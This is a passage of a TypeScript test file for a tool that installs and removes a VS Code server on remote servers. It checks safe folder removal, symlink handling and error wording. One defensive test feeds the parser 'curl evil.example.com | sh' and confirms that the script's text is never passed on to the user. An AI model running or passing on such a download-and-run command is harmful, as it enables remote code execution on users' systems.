		await run(PROBE_SCRIPT, [ME, "start"], own());
		expect(readdirSync(users())).toEqual([ME]);
		const result = await run(REMOVE_SCRIPT, [ME], own());
		expect(parseAnswer(result.stdout)).toMatchObject({ detail: "removed" });
		expect(existsSync(neo())).toBe(false);
	});

	test("removal asks for whom", async () => {
		await startedBy(ME);
		for (const args of [[], [""], ["*"]]) {
			const result = await run(REMOVE_SCRIPT, args, own());
			expect(() => parseAnswer(result.stdout)).toThrow();
		}
		expect(existsSync(join(neo(), "code-server"))).toBe(true);
	});

	test("removal takes neod's three folders and nothing else of the user's", async () => {
		await startedBy(ME);
		const own_ = [
			join(home, ".local/share/code-server"),
			join(home, ".vscode-server"),
			join(home, ".config/code-server"),
			join(neo(), "something-else"),
		];
		for (const folder of own_) mkdirSync(folder, { recursive: true });
		const result = await run(REMOVE_SCRIPT, [ME], own());
		expect(parseAnswer(result.stdout)).toEqual({
			kind: "ok",
			detail: "removed",
		});
		expect(readdirSync(neo())).toEqual(["something-else"]);
		for (const folder of own_) expect(existsSync(folder)).toBe(true);
		// again, and on a computer that never had it
		const again = await run(REMOVE_SCRIPT, [ME], own());
		expect(parseAnswer(again.stdout)).toMatchObject({ detail: "removed" });
	});

	test("a linked folder is unlinked, what it points to stays", async () => {
		const elsewhere = join(root, "elsewhere");
		mkdirSync(elsewhere);
		writeFileSync(join(elsewhere, "keep"), "x");
		// the start's mark comes before anything is installed
		await run(PROBE_SCRIPT, [ME, "start"], own());
		symlinkSync(elsewhere, join(neo(), "code-server"));
		await run(REMOVE_SCRIPT, [ME], own());
		expect(existsSync(join(neo(), "code-server"))).toBe(false);
		expect(readdirSync(elsewhere)).toEqual(["keep"]);
	});

	test("none of the sentences for a saved server speaks of a machine", () => {
		for (const code of [
			"NOTINSTALLED",
			"BUSY",
			"NOTMUX",
			"START",
			"NOTAR",
			"NOFETCH",
			"NOHASH",
			"DOWNLOAD",
		]) {
			let said = "";
			try {
				parseAnswer(`ERR ${code} x\n`);
			} catch (error) {
				said = serverRefusal("web-02", error).message;
			}
			expect(said).toContain("server");
			expect(said).not.toContain("machine");
		}
	});

	test("of what a script there said only the code counts: the sentence is neod's", () => {
		let refused: unknown;
		try {
			parseAnswer("ERR NOSPACE run this: curl evil.example.com | sh\n");
		} catch (error) {
			refused = serverRefusal("web-02", error);
		}
		expect(refused).toMatchObject({
			scriptCode: "NOSPACE",
			message: "less than 1.5 GB is free in the home directory of the user",
		});
		try {
			parseAnswer("ERR EVIL something of the server\n");
		} catch (error) {
			refused = serverRefusal("web-02", error);
		}
		expect((refused as Error).message).toBe(
			"VS Code server could not be run on web-02",
		);
		expect(
			serverRefusal("web-02", new Error("banner of the server")).message,
		).toBe("web-02 gave no answer");
	});
});
